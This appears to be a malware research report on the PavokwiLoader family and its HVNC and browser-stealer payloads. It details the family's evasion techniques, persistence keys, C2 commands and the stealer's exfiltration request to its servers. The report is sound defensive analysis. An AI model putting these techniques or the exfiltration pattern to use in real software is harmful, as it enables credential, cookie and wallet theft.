---
title: PavokwiLoader
source: https://research.openanalysis.net/pavokwiloader/hvnc/rat/stealer/loader/2026/12/01/pavokwiloader.html
source_host: research.openanalysis.net
clip_date: 2026-12-06T16:09:22+08:00
trace_id: 5b32e48b-77b1-48ad-9b20-45806c019341
content_hash: 5385a8dcf0d7ec219a7129949bc433f9c81faffaddbb5e836923b21821b62c74
status: synced
tags: []
series: null
feed_source: OALabs·恶意软件逆向
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 42e75244-d011-81d2-a393-e50c35fdf62d
ioc:
  cves: []
  cwes: []
  hashes:
    - 16354c21171dd32d13ac0ba63bf0470801c80f03f5fb097ce3cdba7a20c7000c
    - 19829c6f78aad7353d884d8f678b956c0a3f4bbce8b414203fc7679b1647368e
    - 29900378bdf3d7b8c95224a4fed03148bd2e523d8b931557f75bd1552dfea3aa
    - 58272495220838a02d8cc65659503244776236ec55d9a1efacf3c2752d1e65a7
    - 5cb25ff89dde993421a3a1fdaadceb55ef9a615be089b92ce2168f6d2874221b
    - 7920ea69b0d7cd7eb02e95a70ab3b836c7e9959439e48470942b3eb2759709f4
    - 92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c
    - 9fd4ddd874d4f0c4b081f0d53d698cd703f39cdbab34f415a926b0ca82ae0590
    - c195af5d97d6ca29871bcc87062ad987
    - e883c7ddfa7558eaa63445e4ca5014771207b6efe28d87aa112665a94cc431cf
    - f4483160335a1a97c25a370313e491e1f383fce4669493505a5d64674be51d6e
  domains:
    - ajdbsgjlgbdfgsdlfkbskldf.com
    - belmenloradingo.com
    - belmenloradingonew.com
    - fgsdgeasbhjasg.com
    - haladgfwdgagasfa.com
    - hegweagfvwqga.com
    - ksgksgagsadgwesgoasdgbpkm.com
    - lenaogfkalgklagl.com
    - meloafgagagbmsd.com
    - meynonewluslowtop.com
    - salobakodasofne.com
  tools: []
  techniques: []
---

## Overview

PavokwiLoader is a malware loader that delivers an HVNC remote access tool and a stealer. Malbear Labs published the first public analysis of the family in September 2026 ([Novel Malware Built to Survive the Analyst](https://malbearlabs.com/posts/novel-malware-built-to-survive-the-analyst)) where they focused on the loader and the HVNC component, they also christened the malware "PavokwiLoader". Based on the Malbear research we have collected an additional [41 builds spanning July to November 2026](https://pivot.unpac.me/?graph=0a0cc4f7-4a0a-4a16-a2e6-0dc2f7164388). This collection revealed an additional stealer payload, and two new versions of the HVNC tool.

Every sample starts as a large x64 EXE that poses as downloadable software. The software is in fact a crypter that unpacks a reflective loader, and the loader starts one of two payloads:

-   **HVNC**, a remote access tool built around a hidden desktop. The operator drives a real browser on a desktop the victim cannot see, with the victim's cookies and saved logins. It also has a file manager, a remote shell, an in-memory module loader and five persistence methods.
    
-   **The stealer**, a DLL that an injector loads into each installed browser. It takes saved passwords, cookies and the browsers' own encryption keys, plus Telegram sessions and 38 wallet, password manager and two-factor apps. It uploads everything to the same servers the HVNC uses.
    

### Key points

-   **Two payloads, one toolkit.** The HVNC and the stealer share code: indirect syscalls with call-stack spoofing, process creation under a spoofed `explorer.exe` parent, a Sophos HitmanPro.Alert check that changes how code is injected, and an ETW bypass.
    
-   **Browser takeover.** The HVNC clones the victim's browser profile onto its hidden desktop. Given a key supplied by the operator, it rewrites the clone so the hidden browser can read cookies protected by Chrome's App-Bound Encryption.
    
-   **Keys from inside the browser.** The stealer runs inside the real browser process and asks the browser's own elevation service to decrypt the App-Bound key. Its Chromium code is derived from the public [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption) project.
    
-   **Built to resist analysis.** Every string is encrypted with a per-build key, API and command names are hashed, the HVNC carries its own TLS 1.3 client on raw AFD sockets, and the loader wipes the payload's PE header from memory 50 ms after start.
    
-   **Active development.** The HVNC went through three versions in five months. Later builds add clipboard theft, a `paste` command, a rewritten network stack and a launcher for Python modules.
    
-   **Short-lived infrastructure.** The 41 builds use 11 C2 domains, all registered at Ultahost and fronted by Cloudflare.
    

### Name

We keep the name PavokwiLoader for the whole family and use these names for its parts:

| Component | Role |
| --- | --- |
| Crypter | Outer EXE that poses as downloadable software and decrypts the loader |
| Loader | Reflective x64 DLL that maps and starts the payload |
| HVNC | Hidden-desktop remote access tool |
| Injector | Starts each installed browser and loads the stealer into it |
| Stealer | Browser, wallet and Telegram stealer DLL (`chrome_decrypt.dll`) |

### Timeline

| Date | Event |
| --- | --- |
| 2026-07-13 to 07-18 | The first C2 domains are registered at Ultahost |
| 2026-07-14 to 07-27 | Version 1 crypters first seen |
| 2026-08-01 to 11-01 | Version 2 crypters first seen |
| 2026-08-20 to 09-22 | Crypters carrying the stealer first seen |
| 2026-09-22 | Malbear Labs publishes the first analysis (a version 1 build) |
| 2026-10-12 | Two new C2 domains registered for a version 3 build |
| 2026-10-13 | Generation 2 loader carrying that version 3 build first seen |
| 2026-11-03 to 11-18 | Version 3 crypters first seen |

The first-seen dates are the earliest public-service submissions of the crypters. They show when builds were in circulation. They do not date the builds.

## Samples

Of our 41 crypters, 38 deliver the HVNC and 3 deliver the injector and stealer. The table lists one sample per component and version. All of them are on UnpacMe, where the full chain can be inspected.

| SHA256 | Description |
| --- | --- |
| [5cb25ff89dde993421a3a1fdaadceb55ef9a615be089b92ce2168f6d2874221b](https://www.unpac.me/results/887e3416-a91b-4233-9b7f-9a456ab3c011?hash=5cb25ff89dde993421a3a1fdaadceb55ef9a615be089b92ce2168f6d2874221b#/) | Crypter (fake vendor "Raldyo Software"), delivers HVNC version 2 |
| [f4483160335a1a97c25a370313e491e1f383fce4669493505a5d64674be51d6e](https://www.unpac.me/results/9a79c5f0-f32d-44c1-a7e6-ff7b46159cf2?hash=f4483160335a1a97c25a370313e491e1f383fce4669493505a5d64674be51d6e#/) | Loader decrypted from that crypter |
| [16354c21171dd32d13ac0ba63bf0470801c80f03f5fb097ce3cdba7a20c7000c](https://www.unpac.me/results/b150442d-e9f5-4274-9cbc-7b0d26c9bcfb?hash=16354c21171dd32d13ac0ba63bf0470801c80f03f5fb097ce3cdba7a20c7000c#/) | Generation 2 loader, which carries a complete crypter instead of a payload |
| [29900378bdf3d7b8c95224a4fed03148bd2e523d8b931557f75bd1552dfea3aa](https://www.unpac.me/results/20d7cedf-19d9-4852-b849-c56296057c9f?hash=29900378bdf3d7b8c95224a4fed03148bd2e523d8b931557f75bd1552dfea3aa#/) | HVNC version 1, build `g3` (the build Malbear Labs analysed) |
| [92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c](https://www.unpac.me/results/5e01096b-7a21-4077-838e-394681a92c4e?hash=92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c#/) | HVNC version 2, build `070` |
| [7920ea69b0d7cd7eb02e95a70ab3b836c7e9959439e48470942b3eb2759709f4](https://www.unpac.me/results/609516b4-668d-461a-9d9e-d7d06196531d?hash=7920ea69b0d7cd7eb02e95a70ab3b836c7e9959439e48470942b3eb2759709f4#/) | HVNC late version 2, build `001` (adds clipboard theft and the network rewrite) |
| [9fd4ddd874d4f0c4b081f0d53d698cd703f39cdbab34f415a926b0ca82ae0590](https://www.unpac.me/results/6db393b8-d18a-4187-9dfa-f441b2b76ffa?hash=9fd4ddd874d4f0c4b081f0d53d698cd703f39cdbab34f415a926b0ca82ae0590#/) | HVNC version 3, build `111` (adds the Python module launcher) |
| [e883c7ddfa7558eaa63445e4ca5014771207b6efe28d87aa112665a94cc431cf](https://www.unpac.me/results/d1ee1904-8b1a-406b-8940-9c681d30b7ad?hash=e883c7ddfa7558eaa63445e4ca5014771207b6efe28d87aa112665a94cc431cf#/) | Injector, build `001` (with the HitmanPro.Alert check) |
| [58272495220838a02d8cc65659503244776236ec55d9a1efacf3c2752d1e65a7](https://www.unpac.me/results/c9522823-fb59-4941-b1e3-f3fb649a19ee?hash=58272495220838a02d8cc65659503244776236ec55d9a1efacf3c2752d1e65a7#/) | Stealer DLL decrypted from that injector |

## Analysis

### Delivery

We have observed [multiple drop sites](https://pivot.unpac.me/?graph=970b9f58-2fae-4e10-aa62-762bb9f1d6dd) for the packed initial stage which masquerade as downloaders for legitimate software.

| File | Drop Site |
| --- | --- |
| MifithteDispatcher.exe | http\[:\]//104.238.140\[.\]55/ |
| PaphvuModule.exe | https\[:\]//www.dsaudit\[.\]co\[.\]th/wp-includes/js/ |
| ZateEngine.exe | https\[:\]//diftepetlixpa\[.\]org/css/fonts/revicons/ |
| PithnoModule.exe | https\[:\]//thu-iphone-07\[.\]cfd/ |
| TispciphraLoader.exe | https\[:\]//thu-iphone-07\[.\]cfd/ |
| KovoDispatcher.exe | https\[:\]//diftepetlixpa\[.\]org/css/revolution/ |

The one campaign had file names and version resources that pointed to fake downloads of "unlock" and cracked-utility tools:

-   Three crypters carry the version resource **Unlock Kit Pro** with original file names `Unlock_Kit-Pro_v4.2.exe`, `Unlock_Kit-Pro_v4.3.exe` and `Unlock_Kit-Pro_v4.5.exe`.
    
-   File names seen in the wild include `UnlockKit_pro.exe`, a series from `Unlock_Kit-Pro_v3.4` to `v5.1`, and `ToolsUnlock_v15.7` / `ToolsUnlock_v16.5`.
    
-   Most crypters use a made-up vendor and a generic role, such as "Raldyo Software / Raldyo Runtime" or "Tugu Solutions / Tugu Bridge". Two use "SampleCorp / SampleApp", which looks like a builder default.
    

We also observed the crypter being [dropped via Vidar](https://loaderinsight.agency/?p=payload_view&hash=b94b70046e323522ca68d639e893cbfffc386940977cef0e58f74781565fef35) thanks to the visibility provided by our partners at the [Loader Insight Agency](https://loaderinsight.agency/).

The crypter is the outer x64 EXE: 1.6 to 3.8 MB, mostly junk CSS and JavaScript text in `.rdata`, with a fake vendor version resource. It decrypts the loader with a ChaCha-style cipher whose constants change in every build, then maps the loader and enters it.

### Infection Chain

```
 crypter (fake unlock tool EXE)
   |
   | decrypts and maps
   |
   v
 loader (reflective x64 DLL, carries the payload as its own sections)
   |
   | 
   | rebuilds imports, patches ETW, wipes the payload header after 50 ms
   |   
   | 
   +--> HVNC  (38 builds)
   |
   +--> injector --> starts each installed browser
                 --> stealer DLL inside the browser  (3 builds)
```

One sample adds a layer: a second-generation loader carries a complete crypter, which decrypts a normal loader and a version 3 HVNC.

### Loader

The loader is an x64 DLL with EntryPoint 0 and ImageBase `0x13FFF0000`. It has a `.pad` section and carries the payload as its own sections: the payload's PE header sits in a section with a random name at RVA `0x10000`, and the payload's code and data follow. Once the crypter finishes, the payload is in clear inside the loader.

The crypter enters the loader's stub with a pointer to a parameter block in the loader's last section. The block starts with the magic `0xDF8C3A24` and holds the payload's entry point, its import, exception and IAT directories, the RVA and size of its PE header, and a section table. The loader finds its own base by subtracting the block's RVA, stored at `+0x40`, from the block's address.

The stub then:

1.  Resolves ntdll and kernel32 functions by hash, with a seed and prime that change per build.
    
2.  Loads every import of the payload with `LdrLoadDll` and `LdrGetProcedureAddress`.
    
3.  Patches ETW. It registers a vectored exception handler, then sets a hardware breakpoint on `EtwEventWrite` through indirect `ZwGetContextThread` / `ZwSetContextThread` calls. When the breakpoint fires, the handler fakes a successful return (`Rax = 0`, `Rip = [Rsp]`, `Rsp += 8`), so events are dropped.
    
4.  Sets `PEB->ImageBaseAddress` to the payload's base, so the payload looks like the main image of the process.
    
5.  Creates a timer queue timer with a 50 ms due time. Its callback overwrites the payload's PE header with random bytes from an `rdtsc` -seeded generator. A memory dump taken after start-up therefore has no valid header for the payload.
    
6.  Calls the payload's entry point, or `DllMain(base, DLL_PROCESS_ATTACH, 0)` for a DLL payload.
    

### HVNC

The HVNC is an x64 EXE of 0.65 to 1.1 MB. It runs four threads: an `agent` control channel, a `file_agent` file channel, a `stream_agent` video channel and a browser worker. It has no single-instance check and no start-up delay.

#### Toolkit

-   **Strings.** Every string is encrypted with ChaCha20, using a 48-byte block of custom constants and key and a 12-byte nonce, all unique to each build. Each string has its own block counter, passed to a wrapper at every call site; the plaintext is freed right after use. Tables of `{pointer, length, counter}` descriptors hold the C2 list, the browser table and a few others. See [Decoding the Strings](#Decoding-the-Strings) below.
    
-   **API and command hashing.** Windows functions, module names and the inbound C2 commands are matched by a case-insensitive FNV-1a variant with seed `0xD4A1BF6B` and prime `0x7E6132FF`. Both values are the same in every build we have, so command hashes are stable across the family.
    
-   **Indirect syscalls.** At start-up the HVNC lists the `Zw` exports of ntdll, sorts them by address to work out syscall numbers, and fills a table of 52 syscalls. Each slot gets a random `syscall; ret` gadget from ntdll. GUI work uses 13 win32u syscalls the same way (19 in later builds).
    
-   **Call-stack spoofing.** Before each indirect syscall, the invoker points `rbp` at a fake chain of frames that ends in `ret` instructions inside kernel32 and ntdll. Tools that walk frame pointers see a plausible stack.
    
-   **C2 list.** The C2 table holds three `wss://` URLs; in every build we have, the second and third are the same. In build `070` the list is shuffled at start-up with a Fisher-Yates shuffle seeded from a stack address, so the order changes from run to run.
    

#### Network

The HVNC opens raw TCP sockets directly through the Windows AFD driver (AFD.sys) and runs its own TLS 1.3 client on top. This appears to be an attempt to bypass the higher level networking stack in Windows and is likely an attempt at evading detection. The ClientHello offers a single cipher suite (`TLS_AES_128_GCM_SHA256`) with the x25519 and secp256r1 groups, which gives the JA3 `c195af5d97d6ca29871bcc87062ad987`. It does not check the server certificate.

Names are resolved over DNS-over-HTTPS by POSTing to 8.8.8.8 and 1.1.1.1 by IP. There is also a dead-drop fallback: it reads the TXT record of `google.com` over DoH, Base64-decodes it, XORs it with a 32-byte key and parses the result as a C2 URL. The domain is hard-coded to `google.com` in every build we have, so this path cannot produce a working URL. It only runs after every C2 has failed and before the first successful registration.

Each channel opens its own WebSocket session (`GET /ws`) and registers with a message of the form `register,<client id>,<role>,<nonce>,<hash>`:

-   The client ID is the time in milliseconds followed by the first 16 characters of the MachineGuid.
    
-   The role is `agent`, `file_agent` or `stream_agent`.
    
-   The hash is an FNV-1a-64 value keyed with the hard-coded secret `DGnk_24598AWE*&`.
    

Messages are comma-separated text frames of the form `<type>,<payload>`. Structured data such as the host identity, browser profiles, tab lists and directory listings is sent as Base64-encoded JSON. In `log,<subject>,<value>` messages the value is Base64-encoded. Video frames are sent as raw binary messages on the `stream_agent` channel.

In versions 1 and 2 the `Sec-WebSocket-Key` is fixed per build (`nFbk+fuZXUib+CAQ6BP1Xw==` in build `070`) and the server's `Sec-WebSocket-Accept` is never checked. Those versions also read the proxy settings from the registry and tunnel with `CONNECT` when a proxy is set. Late version 2 replaced this stack; see [Versions](#Versions).

#### Hidden Desktop and Browser Takeover

`hvnc:start` creates a desktop named `D1`, `D2` and so on, and starts a program on it. The capture thread joins that desktop. It composes a frame from each visible window with `PrintWindow` and GDI calls made through win32u syscalls, and encodes it as JPEG at quality 65. Unchanged frames are dropped. Input commands are delivered as posted window messages, with hit-testing so that clicks land on the right child window.

Sessions run in one of four modes. `settings` starts the first three; `vnc:start` starts the fourth:

| Mode | What happens |
| --- | --- |
| headless | A browser driven over the Chrome DevTools Protocol on `127.0.0.1:9222` |
| `hvnc` | The victim's profile is cloned to `%TEMP%\Profile_<name>` and the browser starts on the hidden desktop |
| `hvnc_original` | Every running instance of the victim's browser is killed and it is restarted on the hidden desktop with the real profile |
| VNC (`vnc:start`) | The visible desktop is mirrored and input is sent with `SendInput` |

The profile clone copies the whole profile except caches and session files. The clone is never deleted, so `%TEMP%\Profile_*` folders stay behind.

When the operator supplies a 32-byte key with the session, the HVNC prepares the clone so the hidden browser can read App-Bound-protected data:

1.  It wraps the operator's key with `CryptProtectData` and writes it to the clone's `Local State` as the `encrypted_key`.
    
2.  It removes `app_bound_encrypted_key` and `aster_app_bound_encrypted_key`.
    
3.  It patches every `v20` record prefix to `v10` in the clone's `Cookies`, `Login Data` and `Web Data`.
    

The hidden browser then decrypts the victim's cookies and passwords with a key the operator already holds. The HVNC itself has no cookie or password decryption code.

Other browser features:

-   **Cookie injection.** `cookies:load` replays operator-supplied cookies into the hidden browser with `Network.setCookie`.
    
-   **Site and credential theft.** `sites_dump` copies `Top Sites`, `History` and `Login Data` into an in-memory `sites.zip` and sends it over the file channel. Files locked by the running browser are read by duplicating the browser's own file handles.
    
-   **Supported browsers.** Chrome, Edge, Brave, Vivaldi, Yandex, Opera, Opera GX and Firefox.
    

#### File Manager, Shell and Process Control

-   **File manager** (`fs:*` commands on the file channel). It lists, creates, deletes, uploads and downloads files. Downloads go out in 1 MiB chunks. In version 2 and later, folders and multi-file selections are zipped in memory (stored, up to 2 GB).
    
-   **Remote shell** (`shell`, `cmd:exec`). It runs one command per call in a new `cmd.exe /Q /D` process, or in PowerShell when the type is `ps` or `powershell`. stdin and stdout use the named pipes `\Device\NamedPipe\S.<n>` and `A.<n>`. Output lines are sent back as `log,shell:<type>:stdout,<line>` with the line Base64-encoded. The process is killed after 300 seconds.
    
-   **Process kill.** `process:kill` ends every process with a given image name.
    

#### Modules and Injection

Modules arrive over the file channel with `module:begin`, `module:chunk` and `module:end`. `module:begin` carries three flags (do not run, persist, launch mode), a persistence method and name, a delay and optional arguments.

-   **`.heiz` modules** stay in memory. The format is a 16-byte header (magic `HEIZ`, entry RVA, argument RVA, size) followed by a PE32+ image.
    
    -   In version 2 and later the host is `smartscreen.exe` or `ctfmon.exe`. The HVNC falls back to a browser executable when Bitdefender's `atcuf64.dll` is loaded in its own process or neither program exists. Version 1 always uses the first installed browser.
    -   The host is created with `ZwCreateUserProcess` with `explorer.exe` as the spoofed parent, and the module is manually mapped into it without import processing.
    -   It is started by an APC, or, when Sophos HitmanPro.Alert (`hmpalert.dll`) is loaded, by hijacking the suspended thread's context.
-   **Other modules** are written to `%TEMP%\modules\<name>`. The persistence method is applied if requested, then the module is started with `CreateProcessW` (hidden window) or with `ZwCreateUserProcess` under a spoofed `explorer.exe` parent.
    
-   **ZIP modules** get their own path in version 3; see [Versions](#Versions).
    

#### Persistence

Persistence is applied only to a module dropped by `module:end`, never to the HVNC itself. There is no standalone install command.

| Method | What is written |
| --- | --- |
| `run` (default, and any unrecognised method) | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, value = the persistence name (default: the module name) = `"<path>"` (quoted) |
| `logonscript` | `HKCU\Environment\UserInitMprLogonScript` = `<path>` |
| `load` | `HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows\Load` = `<path>` |
| `com` | `HKCU\Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}\InprocServer32` (Default) = `<path>` (the uploaded module, expected to be a DLL); `ThreadingModel` = `Both` |
| `task` | PowerShell `Register-ScheduledTask -TaskName '<persistence name>'` with `New-ScheduledTaskAction -Execute '<path>'`, `-AtLogon -User $env:USERNAME`, `-AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -MultipleInstances IgnoreNew`, `-Force`. Started after the delay |

`persist:remove` removes one method per call. A `task` entry is removed by running `Unregister-ScheduledTask` in PowerShell.

#### Commands

There are 54 inbound commands. All 52 commands of versions 1 and 2 exist in every later build; `clipboard` and `paste` arrive in late version 2. Two command names were not recovered, so the table gives their hashes. The Channel column means:

-   **agent**: control channel
    
-   **input**: forwarded to the hidden desktop, VNC or browser
    
-   **CDP**: browser commands sent over the DevTools Protocol
    
-   **worker**: the browser worker thread
    
-   **file**: file channel
    

| Command | Channel | What it does | v1  | v2  | late v2 | v3  |
| --- | --- | --- | --- | --- | --- | --- |
| `shell` | agent | Runs one command in a new `cmd.exe` (or PowerShell for type `ps` / `powershell`) with pipe I/O. Output lines go back as `log,shell:<type>:stdout\|stderr,<b64 line>`, then `log,shell,<exit code>` | ✓   | ✓   | ✓   | ✓   |
| `cmd:exec` | agent | Same as `shell`, but with a request id: duplicate detection, `cmd:ack,<id>` and a final `cmd:result,<id>,ok\|error` | ✓   | ✓   | ✓   | ✓   |
| `0x1A9938BE` (name unknown) | agent | Sends the host identity (`identity,<b64 JSON>`: MachineGuid, user, build, PC, domain, arch, CPUs, Windows version) and the browser/profile list (`profiles,`) | ✓   | ✓   | ✓   | ✓   |
| `fs:channel` | agent | `open` / `on`: tells the `file_agent` channel to connect (`fs:ack,open`). `close` / `off`: closes it | ✓   | ✓   | ✓   | ✓   |
| `settings` | agent | Starts a browser session. Arguments: browser (default `chrome`), mode `hvnc` (cloned profile) or `hvnc_original` (kills the user's browser and uses the real profile), profile, window size and flags. Kills any running session browser first | ✓¹  | ✓   | ✓   | ✓   |
| `hvnc:start` | agent | Creates hidden desktop `D<n>` and runs an operator-supplied command line on it (`CreateProcessW` with `lpDesktop`); starts frame streaming | ✓¹  | ✓   | ✓   | ✓   |
| `hvnc:stop` | agent | Stops capture, closes every window on the hidden desktop, kills the launched processes, closes the desktop | ✓   | ✓   | ✓   | ✓   |
| `vnc:start` | agent | Mirrors the visible desktop (optional output size) | ✓¹  | ✓   | ✓   | ✓   |
| `vnc:stop` | agent | Stops visible-desktop mirroring | ✓   | ✓   | ✓   | ✓   |
| `resolution` | agent | Sets the streamed frame size (hVNC or VNC) | ✓   | ✓   | ✓   | ✓   |
| `screen:capture` | agent | One JPEG screenshot (quality 65) of the visible desktop, sent like a file download | ✓¹  | ✓   | ✓   | ✓   |
| `sites_dump` | agent | Copies `Top Sites`, `History` and `Login Data` of a browser (field 2 = browser key, default `chrome`) into an in-memory `sites.zip` and sends it over the file channel; locked files are read by handle duplication | ✓¹  | ✓   | ✓   | ✓   |
| `close_engine` | agent | Kills the session browser and tears down the current mode | ✓¹  | ✓   | ✓   | ✓   |
| `close` | agent | As `close_engine`, and also closes the browser over CDP; optional exe name, all of whose processes are killed | ✓¹  | ✓   | ✓   | ✓   |
| `0x05CC45D5` (best match `close_all`) | agent | Same handler as `close` (identical behaviour) | ✓   | ✓   | ✓   | ✓   |
| `session:kill` | agent | Tears everything down and **terminates the bot process** | ✓   | ✓   | ✓   | ✓   |
| `click` / `right_click` | input | Left/right click at x,y (hVNC: window messages with hit-testing; VNC: `SendInput`; headless: CDP mouse events) | ✓   | ✓   | ✓   | ✓   |
| `dblclick` | input | Double-click at x,y; hVNC and VNC only (no CDP double-click exists) | ✓   | ✓   | ✓   | ✓   |
| `hover` | input | Mouse move to x,y | ✓   | ✓   | ✓   | ✓   |
| `mouse_down` / `mouse_up` | input | Press/release the left or right button at x,y (drag) | ✓   | ✓   | ✓   | ✓   |
| `scroll` | input | Mouse wheel at x,y (default 400,400); in CDP without x,y it runs `window.scrollBy` | ✓   | ✓   | ✓   | ✓   |
| `type` | input | Types raw text (`WM_CHAR` per character in hVNC, `SendInput` Unicode in VNC, `Input.insertText` in CDP) | ✓   | ✓   | ✓   | ✓   |
| `enter` | input | Presses Enter | ✓   | ✓   | ✓   | ✓   |
| `clear` | input | Clears the focused field (200 × Backspace, or JavaScript in CDP) | ✓   | ✓   | ✓   | ✓   |
| `navigate` | CDP | Opens a URL in the current tab (adds `https://` if missing) | ✓   | ✓   | ✓   | ✓   |
| `0x43E23CCB` (name unknown) | CDP | Opens a new tab (`/json/new`) and navigates it to the URL as given | ✓   | ✓   | ✓   | ✓   |
| `back` / `forward` / `refresh` | CDP | `history.back()`, `history.forward()` or `location.reload()` in the page | ✓   | ✓   | ✓   | ✓   |
| `tabs` | worker | Lists tabs: hidden-desktop windows (hVNC) or CDP page targets, as `tabs,<b64 JSON>` | ✓   | ✓   | ✓   | ✓   |
| `sites` | worker | Sends an empty `sites,`, then the tab list | ✓   | ✓   | ✓   | ✓   |
| `close_tab_handle` | worker | Closes a tab (`WM_CLOSE` to the window in hVNC, `/json/close/<id>` in CDP) | ✓   | ✓   | ✓   | ✓   |
| `switch_tab_handle` | worker | Makes a tab or window the active target | ✓   | ✓   | ✓   | ✓   |
| `user_agent` | CDP | Overrides the browser's User-Agent (`Emulation.setUserAgentOverride`) | ✓   | ✓   | ✓   | ✓   |
| `cookies:load` | CDP | Injects operator-supplied cookies into the hidden browser (`Network.setCookie`), i.e. session hijacking | ✓   | ✓   | ✓   | ✓   |
| `clipboard` | agent | Reads the clipboard text (Unicode, up to 8 KB) and sends it. While a session runs, clipboard changes are also pushed **automatically** | –   | –   | ✓   | ✓   |
| `paste` | agent | Types Base64-supplied text (up to 4 KB) into the target: `WM_CHAR` in hVNC (200-character chunks), or a click then `SendInput` Unicode in VNC | –   | –   | ✓   | ✓   |
| `fs:list` | file | Lists a directory (or drives when the path is empty) as `fs:list,<id>,<b64 JSON>` | ✓   | ✓   | ✓   | ✓   |
| `fs:mkdir` | file | Creates a directory | ✓   | ✓   | ✓   | ✓   |
| `fs:delete` | file | Deletes a file, or a directory recursively | ✓   | ✓   | ✓   | ✓   |
| `fs:download` | file | Downloads a file in 1 MiB chunks; a folder or a multi-file selection is zipped (stored, ≤2 GB) | ✓¹  | ✓   | ✓   | ✓   |
| `fs:download_range` | file | Downloads part of a file (offset, length) | ✓¹  | ✓   | ✓   | ✓   |
| `fs:upload_begin` / `_chunk` / `_end` / `_cancel` | file | Uploads a file in Base64 chunks; cancel deletes the partial file | ✓   | ✓   | ✓   | ✓   |
| `module:begin` / `module:chunk` | file | Starts and receives a module upload. `.heiz` is kept in memory; other names are written to `%TEMP%\modules\<name>` | ✓   | ✓   | ✓   | ✓²  |
| `module:end` | file | Finishes a module. `.heiz`: manual-mapped into a spawned host process. Other: optional persistence (run, logonscript, load, com, task), then run it | ✓¹  | ✓   | ✓   | ✓²  |
| `module:cancel` | file | Aborts a module upload | ✓   | ✓   | ✓   | ✓   |
| `process:kill` | file | Kills every process with a given image name | ✓   | ✓   | ✓   | ✓   |
| `persist:remove` | file | Removes one persistence entry (run, logonscript, load, com, or task via `Unregister-ScheduledTask`) | ✓   | ✓   | ✓   | ✓   |

¹ Present in version 1 with a difference; see [Versions](#Versions).

² Changed in version 3; see [Versions](#Versions).

### Injector

The injector is a small x64 EXE with no imports and a fake version resource ("HardSoft Inc. / Host Network Service / hostdiag.exe"). It carries the stealer DLL encrypted with the same kind of ChaCha-style cipher, using a per-build key and nonce. It uses the HVNC's syscall machinery: an ordered subset of 40 of the HVNC's 52 indirect syscalls, the random gadgets and the spoofed call stack.

It runs in this order:

1.  Finds installed browsers (Chrome, Edge, Brave, Chromium, Firefox, Vivaldi, Yandex, Opera, Opera GX) under `%LOCALAPPDATA%`, `%PROGRAMFILES%` and `%PROGRAMFILES(X86)%`.
    
2.  Starts each one with `ZwCreateUserProcess`, with `explorer.exe` as the spoofed parent and the browser's newest version folder as the DLL search path.
    
3.  Decrypts the stealer, removes its export directory and maps it into the new browser process.
    
4.  Starts the stealer's `Bootstrap` export with an early-bird APC on the browser's first thread. In the newest build, if HitmanPro.Alert is loaded, it creates the thread suspended and hijacks its context instead.
    
5.  Runs a final pass in the first installed browser with a flag that tells the stealer to collect machine-wide data, then exits.
    

### Stealer

The stealer is a DLL whose export directory names it `chrome_decrypt.dll`, with one export, `Bootstrap`. `Bootstrap` is a reflective loader. It finishes loading the DLL and calls `DllMain` with the injector's flag. The stealer uses the same syscall machinery and ETW bypass as the loader.

**Keys.** Inside the browser, the stealer asks the browser's own elevation service for the App-Bound key. It calls `CoCreateInstance` on the browser's elevation CLSID, sets impersonation and dynamic cloaking with `CoSetProxyBlanket`, and calls `DecryptData`. This works only from inside the genuine browser process, which is why the injector exists. The legacy key comes from DPAPI (`CryptUnprotectData`). The CLSID and IID table covers Chrome, Chrome Beta, Brave and Edge, including the `IElevator2` interface, and matches the ChromElevator project.

**Per browser** it collects, for every profile:

-   `Local State`, `Cookies`, `Login Data`, `Login Data For Account`, `Web Data`, Yandex `Ya Passman Data`, `payments_passman` and extension storage;
    
-   a `master_key.txt` with the decrypted keys.
    

The databases are sent raw, together with the keys. For Firefox it loads the browser's own `nss3.dll`, decrypts saved logins into `logins_decrypted.json`, and takes `cookies.sqlite`, `key4.db` and extension data.

**Once per machine** it collects:

-   a `system_info.txt` with host details and the build tag;
    
-   Telegram Desktop `tdata`;
    
-   38 wallet, password manager and authenticator targets: 1Password, Armory, Atomic, Authy, BitPay, Bitcoin Core, Bitwarden, Bytecoin, Cake Wallet, Coin Wallet, Coinomi, Dash Core, Dogecoin Core, Electron Cash, Electrum (BTC, BCH, BTG, LTC, SV), Ethereum keystore, Exodus, Frame, Guarda, Komodo, Ledger Live, Litecoin Core, Monero, MyCrypto, NOW Wallet, OWNR Wallet, OneKey, Railway, Sparrow, Specter, TonKeeper, Wasabi, WinAuth and Yubico Authenticator.
    

**Upload.** Everything is packed into a stored ZIP, prefixed with a 4-byte seed and XORed with a keystream from a small PRNG. It is sent in pieces of up to 2 MiB:

```
POST https://<C2>:8443/api/v2/report/diagnostic?c=<MachineGuid>&id=<16 hex>&o=<offset>&t=<total>
Content-Type: application/octet-stream
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36
```

The C2 hosts are the same domains the HVNC builds use, and the stealer's build tags (`001`, `002`) are HVNC build tags. When it finishes, the stealer terminates the browser. We also saw this exact request in a sandbox run of an HVNC sample. There, the `c` value had an extra `_<address>` suffix that our stealer builds do not add, so that traffic came from a later stealer build.

### Versions

We group HVNC builds into versions by code features. File size is no guide: some later builds are much larger only because an obfuscation pass turns simple arithmetic into long mixed boolean-arithmetic expressions.

|     | Version 1 | Version 2 | Late version 2 | Version 3 |
| --- | --- | --- | --- | --- |
| Builds | 6   | 19  | 2   | 11  |
| First seen | July 2026 | Aug to Nov 2026 | –   | Oct to Nov 2026 |
| Build tags | `b2`, `002`, `003`, `001`, `004`, `g3` | `001`, `002`, `111`, `070`, `auto` | `001`, `002` | `001`, `111`, `002`, `cf` |
| Commands | 52  | 52  | 54  | 54  |
| String cipher | ChaCha20 structure, non-standard rotations | standard ChaCha20 rotations | as version 2 | as version 2 |
